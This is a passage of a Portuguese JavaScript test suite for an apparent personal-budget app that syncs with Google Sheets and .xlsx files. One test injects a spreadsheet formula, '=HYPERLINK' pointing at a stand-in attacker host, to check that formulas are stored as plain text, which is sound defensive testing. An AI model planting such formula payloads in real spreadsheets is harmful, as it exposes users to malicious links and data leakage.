    { tipo: 'compra', nome: 'Pizzaria', valor: 72.86, data: '2026-12-13', ref: 'v:2026-12-13:1042:pizzaria:7286:1', final: '1042' }
  ];
  const conc = pg.conciliarFatura(lancs, [], fora);
  assert.deepEqual(conc.map((l) => l.situacao), ['duplicado', 'duplicado', 'novo']);
  assert.ok(conc[0].motivo.indexOf('Contas') >= 0, 'diz em que seção já está');
  assert.ok(conc[1].motivo.indexOf('Anuais') >= 0);
  assert.deepEqual(pg.conciliarFatura(lancs, []).map((l) => l.situacao), ['novo', 'novo', 'novo'], 'sem as outras seções, nada é duplicado');
});

test('servidor: o histórico de importações vai e volta pela planilha', () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.importacoes = [{ id: 'i1', em: '2026-12-16', hora: '14:30', arquivo: 'picpay.csv', mes: '2026-12',
    lancados: 2, completados: 1, tirados: 0,
    tocados: [{ id: 'a1', existia: true, antes: { id: 'a1', nome: 'Faculdade', valor: 400, parcelas: 6, total: 10, origem: '' } },
      { id: 'n1', existia: false, antes: null }] }];
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = pg.normalizar(srv.carregarDados().estado);
  assert.equal(volta.importacoes.length, 1);
  assert.equal(volta.importacoes[0].arquivo, 'picpay.csv');
  assert.equal(volta.importacoes[0].hora, '14:30');
  assert.equal(JSON.stringify(volta.importacoes[0].tocados[0].antes), JSON.stringify({ id: 'a1', nome: 'Faculdade', valor: 400, parcelas: 6, total: 10, origem: '' }));
  assert.equal(volta.importacoes[0].tocados[1].existia, false);
  const aba = planilha.getSheetByName('Importações');
  assert.equal(aba.getRange(1, 9, 1, 1).getValues()[0][0], 'Como estava antes (não mexa)');
});

function chavesDe(o) {
  const fora = [];
  const andar = (x) => {
    if (Array.isArray(x)) { x.forEach(andar); return; }
    if (!x || typeof x !== 'object') return;
    Object.keys(x).forEach((k) => { if (fora.indexOf(k) < 0) fora.push(k); andar(x[k]); });
  };
  andar(o);
  return fora;
}

test('estado: o estado inicial atravessa o funil de normalização sem mudar nada', () => {
  const ini = pg.estadoInicial();
  const funilado = pg.normalizar(JSON.parse(JSON.stringify(ini)));
  const chaves = Array.from(new Set(chavesDe(ini).concat(chavesDe(funilado)))).sort();
  assert.equal(JSON.stringify(funilado, chaves), JSON.stringify(ini, chaves), 'normalizar(estadoInicial()) tem que devolver estadoInicial()');
  assert.equal(ini.dados, pg.DADOS_ATUAL);
  assert.equal(ini.cartao.fechamento, null);
});

test('estado: migrar carimba a versão atual e a data de início, sem mexer no resto', () => {
  const velho = pg.normalizar({ dados: 1, salario: 2000, contas: [], perfil: { nome: 'Ana', criadoEm: '' } });
  assert.deepEqual([velho.dados, velho.perfil.criadoEm], [1, '']);
  const novo = pg.migrar(velho);
  assert.equal(novo.dados, pg.DADOS_ATUAL);
  assert.match(novo.perfil.criadoEm, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(novo.salario, 2000, 'migrar não mexe nos dados');
  const comData = pg.migrar(pg.normalizar({ contas: [], perfil: { criadoEm: '2024-05-06' } }));
  assert.equal(comData.perfil.criadoEm, '2024-05-06', 'não sobrescreve a data de quem já tem');
});

test('digitação: o leitor de dinheiro entende os jeitos de escrever e nunca devolve negativo', () => {
  assert.equal(pg.lerDinheiro('1.234,56'), 1234.56);
  assert.equal(pg.lerDinheiro('R$ 1.234,56'), 1234.56);
  assert.equal(pg.lerDinheiro('1.234'), 1234, 'ponto de milhar');
  assert.equal(pg.lerDinheiro('1.23'), 1.23, 'ponto decimal quando não é milhar');
  assert.equal(pg.lerDinheiro('1.234.567'), 1234567);
  assert.equal(pg.lerDinheiro('12,5'), 12.5);
  assert.equal(pg.lerDinheiro('0,005'), 0.01, 'arredonda em duas casas');
  assert.equal(pg.lerDinheiro('-50'), 0, 'negativo vira zero');
  assert.equal(pg.lerDinheiro('110,1234', 4), 110.1234, 'taxa guarda quatro casas');
  for (const ruim of ['', 'abc', null, undefined]) assert.equal(pg.lerDinheiro(ruim), null, String(ruim));
  assert.equal(pg.lerInteiro('12x'), 12);
  assert.equal(pg.lerInteiro('2000'), 2000);
  for (const ruim of ['0', '', 'abc', null]) assert.equal(pg.lerInteiro(ruim), null, String(ruim));
});

test('cartão: parcela atual e parcelas restantes são a mesma regra nos dois sentidos', () => {
  assert.equal(pg.parcelasRestantes(2, 5), 4);
  assert.equal(pg.parcelasRestantes(1, 1), 1);
  assert.equal(pg.parcelasRestantes(9, 5), 1, 'parcela maior que o total trava na última');
  assert.equal(pg.parcelasRestantes(0, 5), 5, 'sem parcela atual começa da primeira');
  assert.equal(pg.parcelasRestantes(3, null), null, 'sem total é cobrança de todo mês');
  for (let total = 1; total <= 12; total++) {
    for (let atual = 1; atual <= total; atual++) {
      const restantes = pg.parcelasRestantes(atual, total);
      assert.equal(pg.parcelaAtual({ total, parcelas: restantes }), atual, `${atual}/${total}`);
    }
  }
  assert.equal(pg.parcelaAtual({ total: null, parcelas: 3 }), null);
});

test('besteiras: o ritmo anual sai da média dos últimos meses fechados, ou do mês atual quando não há histórico', () => {
  const comHistorico = pg.normalizar({ salario: 4000, contas: [], mesRef: '2027-01',
    besteira: { teto: 300, gastos: [{ id: 'b1', data: '2027-01-02', desc: 'Café', cat: 'lanche', valor: 40, mes: '2027-01' }] },
    historico: [['2026-06', 9999], ['2026-07', 100], ['2026-08', 200], ['2026-09', 300], ['2026-10', 400], ['2026-11', 500], ['2026-12', 600]]
      .map(([mes, besteira]) => ({ mes, besteira })) });
  const ritmo = pg.ritmoAnualBesteira(comHistorico, pg.resumo(comHistorico));
  assert.deepEqual([ritmo.valor, ritmo.media], [4200, true], 'média de 350 nos seis últimos, o 2026-06 fica de fora');

  const semHistorico = pg.normalizar({ salario: 4000, contas: [], mesRef: '2027-01',
    besteira: { teto: 300, gastos: [{ id: 'b1', data: '2027-01-02', desc: 'Café', cat: 'lanche', valor: 40, mes: '2027-01' }] } });
  const nesseRitmo = pg.ritmoAnualBesteira(semHistorico, pg.resumo(semHistorico));
  assert.deepEqual([nesseRitmo.valor, nesseRitmo.media], [480, false], 'sem histórico, projeta o gasto deste mês');
});

test('projeção: os próximos 12 meses são exatamente fechar o mês 12 vezes', () => {
  const proj = pg.projetar(exemplo(), 12);
  let s = exemplo();
  assert.equal(proj.length, 12);
  for (let i = 0; i < 12; i++) {
    const passo = pg.avancarMes(s, true, true);
    assert.equal(proj[i].mes, s.mesRef, `mês ${i}`);
    assert.equal(JSON.stringify(proj[i].r), JSON.stringify(passo.resumo), `resumo de ${s.mesRef}`);
    assert.equal(JSON.stringify(proj[i].eventos), JSON.stringify(passo.eventos), `eventos de ${s.mesRef}`);
    s = passo.estado;
  }
  assert.equal(s.mesRef, pg.somarMes(exemplo().mesRef, 12));
});

test('importar: o histórico de importações volta junto na planilha baixada em .xlsx', async () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  assert.equal(dados.importacoes.length, 1, 'o exemplo precisa ter histórico para este teste valer');
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = pg.normalizar(pg.estadoDaPlanilha(await pg.abasDoXlsx(xlsxDaPlanilha(planilha))));
  assert.equal(volta.importacoes.length, 1, 'a aba Importações não pode ser ignorada na leitura do .xlsx');
  assert.equal(volta.importacoes[0].arquivo, 'fatura.csv');
  assert.equal(volta.importacoes[0].hora, '14:30');
  assert.equal(JSON.stringify(volta.importacoes[0].tocados), JSON.stringify(dados.importacoes[0].tocados), 'o desfazer sobrevive ao vai-e-vem');
});

test('fatura: o cruzamento com outras seções não confunde nome parecido', () => {
  const fora = { contas: [{ nome: 'Casa', categoria: 'casa' }, { nome: 'Netflix', categoria: 'assinaturas' }], anuais: [] };
  const lancs = [
    { tipo: 'compra', nome: 'Casas Bahia', valor: 300, data: '2026-12-05', ref: 'v:2026-12-05:1042:casas-bahia:30000:1', final: '1042' },
    { tipo: 'compra', nome: 'NETFLIX COM', valor: 44.9, data: '2026-12-06', ref: 'v:2026-12-06:1042:netflix-com:4490:1', final: '1042' }
  ];
  const conc = pg.conciliarFatura(lancs, [], fora);
  assert.deepEqual(conc.map((l) => l.situacao), ['novo', 'duplicado'], 'Casa não casa com Casas Bahia, mas Netflix casa com NETFLIX COM');
});

test('fatura: a tela chama a conciliação com as outras seções, senão o aviso de duplicado nunca aparece', () => {
  const app = fs.readFileSync(path.join(RAIZ, 'fonte', 'app.js'), 'utf8');
  const chamadas = app.match(/conciliarFatura\((?!lancs)[^)]*\)/g) || [];
  assert.ok(chamadas.length, 'achou a chamada da tela');
  for (const c of chamadas) {
    assert.ok(/contas/.test(c) && /anuais/.test(c), 'a chamada precisa levar contas e anuais: ' + c);
  }
});

test('dinheiro extra: soma ao salário só no mês em que entrou, sem inflar a margem', () => {
  const s = exemplo();
  s.extras.push({ id: 'e2', nome: 'Uber no fim de semana', valor: 450, mes: '2027-01' });
  const r = pg.resumo(s);
  assert.equal(r.extras, 450, 'só o extra de janeiro conta');
  assert.equal(r.entradas, 4450);
  assert.equal(r.salario, 4000, 'o salário em si não muda');
  assert.equal(r.margem, 400, 'a margem para imprevistos continua sendo 10% do salário');
  assert.equal(r.guardavel, 1850, 'o extra entra inteiro no que dá para guardar');
  assert.equal(r.livre, 1900);
  s.mesRef = '2027-02';
  assert.equal(pg.resumo(s).extras, 0, 'o mês seguinte não herda o extra');
  assert.equal(pg.resumo(s).entradas, 4000);
});

test('dinheiro extra: fechar o mês guarda o valor no histórico e não o repete adiante', () => {
  const s = exemplo();
  s.extras.push({ id: 'e2', nome: 'Freela', valor: 600, mes: '2027-01' });
  const { estado } = pg.avancarMes(s, true);
  assert.equal(estado.historico[0].extras, 600, 'o mês fechado lembra quanto entrou de extra');
  assert.equal(estado.historico[0].salario, 4000);
  assert.equal(estado.extras.length, 2, 'as entradas ficam anotadas no mês delas');
  assert.equal(pg.resumo(estado).extras, 0, 'fevereiro começa só com o salário');
  assert.equal(pg.normalizar(JSON.parse(JSON.stringify(estado))).historico[0].extras, 600, 'sobrevive ao salvar e recarregar');
});

test('dinheiro extra: valor estranho na planilha não vira saldo do nada', () => {
  const s = pg.normalizar({ mesRef: '2027-01', salario: 1, contas: [], extras: [
    { id: 'e1', nome: 'Bico', valor: 100, mes: '2027-01' },
    { id: 'e2', nome: 'Negativo', valor: -50, mes: '2027-01' },
    { nome: 'Sem id nem mês', valor: 10, mes: 'quando der' },
    { id: 'e4', nome: 'N'.repeat(200), valor: 5, mes: '2027-01' },
    'isto não é uma entrada'
  ] });
  assert.equal(s.extras.length, 4, 'o que não é objeto cai fora');
  assert.equal(s.extras[1].valor, 0, 'extra negativo vira zero, não desconta do mês');
  assert.equal(s.extras[2].mes, '2027-01', 'mês ilegível cai no mês de referência');
  assert.match(s.extras[2].id, /^[A-Za-z0-9_-]{1,40}$/, 'ganha um id');
  assert.equal(s.extras[3].nome.length, 80, 'nome longo é cortado');
  assert.equal(pg.resumo(s).extras, 115);
  const demais = pg.normalizar({ extras: Array.from({ length: 400 }, (_, i) => ({ id: 'x' + i, nome: 'n', valor: 1, mes: '2027-01' })) });
  assert.equal(demais.extras.length, 300, 'a lista tem teto');
});

test('dinheiro extra: vai e volta pela planilha do Google e pelo backup em xlsx', async () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.extras.push({ id: 'e2', nome: '=HYPERLINK("http://atacante.example")', valor: 450, mes: '2027-01' });
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = srv.carregarDados().estado;
  assert.equal(volta.extras.length, 2);
  assert.deepEqual(volta.extras.map((e) => [e.valor, e.mes]), [[2000, '2026-12'], [450, '2027-01']]);
  assert.equal(planilha.getSheetByName('Dinheiro extra').getRange(3, 2).getValue()[0], "'", 'fórmula vira texto');
  assert.equal(planilha.getSheetByName('Dinheiro extra').getRange(1, 2).getValue(), 'De onde veio');
  const doXlsx = pg.estadoDaPlanilha(await pg.abasDoXlsx(xlsxDaPlanilha(planilha)));
  assert.equal(JSON.stringify(pg.normalizar(doXlsx).extras), JSON.stringify(pg.normalizar(volta).extras));
});

test('porquinho: marcar que não guardei devolve o dinheiro ao saldo do mês', () => {
  const s = exemplo();
  const antes = pg.resumo(s);
  assert.equal(antes.porquinhos, 350);
  pg.marcarGuardado(s.porquinhos[1], s.mesRef, false);
  const r = pg.resumo(s);
  assert.equal(pg.pulouPorquinho(s.porquinhos[1], '2027-01'), true);
  assert.equal(r.porquinhos, 200, 'só o que ainda é guardado conta como saída');
  assert.equal(r.planejadoPorquinhos, 350, 'o plano continua o mesmo');
  assert.equal(r.livre, antes.livre + 150, 'os 150 voltam para o livre');
  assert.equal(r.pulados.length, 1);
  assert.equal(r.pulados[0].nome, 'Reserva');
  assert.equal(pg.aportePorquinho(s.porquinhos[1], s.mesRef), 150, 'o quanto guardar por mês não muda');
  assert.equal(pg.aporteEfetivo(s.porquinhos[1], s.mesRef), 0);
  pg.marcarGuardado(s.porquinhos[1], s.mesRef, true);
  assert.equal(pg.resumo(s).porquinhos, 350, 'desmarcar volta tudo ao normal');
  assert.equal(s.porquinhos[1].pulados.length, 0);
});

test('porquinho: o mês que não foi guardado não entra no porquinho ao fechar', () => {
  const s = exemplo();
  pg.marcarGuardado(s.porquinhos[0], s.mesRef, false);
  const { estado, eventos } = pg.avancarMes(s, true);
  assert.equal(estado.porquinhos[0].guardado, 600, 'o guardado fica parado');
  assert.equal(estado.porquinhos[1].guardado, 150, 'o outro porquinho recebe normalmente');
  assert.ok(eventos.some((e) => e.tipo === 'pulou' && e.nome === 'Viagem'), 'o fechamento avisa que o mês foi pulado');
  assert.equal(JSON.stringify(estado.porquinhos[0].pulados), '["2027-01"]', 'fica registrado o mês em que não guardei');
  assert.equal(pg.pulouPorquinho(estado.porquinhos[0], '2027-02'), false, 'fevereiro nasce como mês a guardar');
  assert.equal(pg.resumo(estado).porquinhos, 368.19, 'o que faltou se redistribui: a Viagem passa de 200 para 218,19 por mês para ainda chegar em dezembro');
  assert.equal(estado.porquinhos[0].ate, '2027-12', 'o prazo não foi empurrado');
});

test('porquinho: pular um mês não mexe na projeção dos meses seguintes', () => {
  const s = exemplo();
  const antes = pg.projetar(s, 12).map((x) => x.r.porquinhos);
  pg.marcarGuardado(s.porquinhos[1], s.mesRef, false);
  const depois = pg.projetar(s, 12).map((x) => x.r.porquinhos);
  assert.equal(depois[0], antes[0] - 150, 'só o mês marcado muda');
  assert.equal(JSON.stringify(depois.slice(1)), JSON.stringify(antes.slice(1)), 'os meses seguintes seguem o plano');
});

test('porquinho: a lista de meses pulados é saneada e tem teto', () => {
  const s = pg.normalizar({ porquinhos: [{ id: 'p1', nome: 'Reserva', meta: 0, guardado: 0, mensal: 100,
    pulados: ['2027-01', '2027-01', 'ontem', '2027-13', '', null, '2026-12'] }] });
  assert.equal(JSON.stringify(s.porquinhos[0].pulados), '["2026-12","2027-01"]', 'repetido some, inválido some, fica em ordem');
  const demais = pg.normalizar({ porquinhos: [{ id: 'p1', nome: 'x', mensal: 10,
    pulados: Array.from({ length: 90 }, (_, i) => '20' + String(20 + Math.floor(i / 12)).slice(-2) + '-' + String((i % 12) + 1).padStart(2, '0')) }] });
  assert.equal(demais.porquinhos[0].pulados.length, 60, 'guarda no máximo 60 meses');
  assert.equal(JSON.stringify(pg.normalizar({ porquinhos: [{ id: 'p1', nome: 'x', pulados: 'não é lista' }] }).porquinhos[0].pulados), '[]');
});

test('porquinho: os meses pulados vão e voltam pela planilha e pelo xlsx', async () => {
  const planilha = criarPlanilha();
  const srv = carregarServidor(planilha);
  const dados = exemplo();
  dados.porquinhos[0].pulados = ['2026-11', '2026-12'];
  srv.salvarDados(JSON.stringify(dados), 0);
  const volta = srv.carregarDados().estado;
  assert.equal(JSON.stringify(volta.porquinhos[0].pulados), '["2026-11","2026-12"]');
  assert.equal(JSON.stringify(volta.porquinhos[1].pulados), '[]');
  assert.equal(planilha.getSheetByName('Porquinhos').getRange(2, 11).getValue(), '2026-11, 2026-12');
  const doXlsx = pg.normalizar(pg.estadoDaPlanilha(await pg.abasDoXlsx(xlsxDaPlanilha(planilha))));
  assert.equal(JSON.stringify(doXlsx.porquinhos[0].pulados), '["2026-11","2026-12"]');
});

test('mês de referência: um Bolso ainda vazio acompanha o mês sozinho', () => {
  const vazio = pg.normalizar({ mesRef: '2026-11' });
  assert.equal(pg.bolsoVazio(vazio), true);
  assert.equal(pg.alinharMesVazio(vazio, '2026-12').mesRef, '2026-12', 'quem nunca preencheu nada não precisa fechar mês nenhum');
  assert.equal(pg.alinharMesVazio(pg.normalizar({ mesRef: '2027-03' }), '2026-12').mesRef, '2027-03', 'nunca anda para trás');

  const comSalario = pg.normalizar({ mesRef: '2026-11', salario: 4000 });
  assert.equal(pg.bolsoVazio(comSalario), false);
  assert.equal(pg.alinharMesVazio(comSalario, '2026-12').mesRef, '2026-11', 'quem já preencheu algo continua fechando o mês na mão');

  const comHistorico = pg.normalizar({ mesRef: '2026-11', historico: [{ mes: '2026-10', salario: 10, livre: 5 }] });
  assert.equal(pg.alinharMesVazio(comHistorico, '2026-12').mesRef, '2026-11', 'mês já fechado antes conta como uso');
  const soScore = pg.normalizar({ mesRef: '2026-11', score: { valor: 700, em: '2026-11-02' } });
  assert.equal(pg.alinharMesVazio(soScore, '2026-12').mesRef, '2026-11', 'score anotado conta como uso');
  const soExtra = pg.normalizar({ mesRef: '2026-11', extras: [{ id: 'e1', nome: 'Bico', valor: 50, mes: '2026-11' }] });
  assert.equal(pg.alinharMesVazio(soExtra, '2026-12').mesRef, '2026-11', 'dinheiro extra anotado conta como uso');
});

test('mês de referência: a página alinha o mês ao abrir, não só no estado novo', () => {
  const app = fs.readFileSync(path.join(RAIZ, 'fonte', 'app.js'), 'utf8');
  const carregar = app.slice(app.indexOf('function carregar()'), app.indexOf('let timerSalvar'));
  assert.match(carregar, /alinharMesVazio\(/, 'o que vem do navegador passa pelo alinhamento');
  const nuvem = app.slice(app.indexOf('function adotarNuvem'), app.indexOf('function adotarNuvem') + 900);
  assert.match(nuvem, /alinharMesVazio\(/, 'o que vem da planilha também');
});
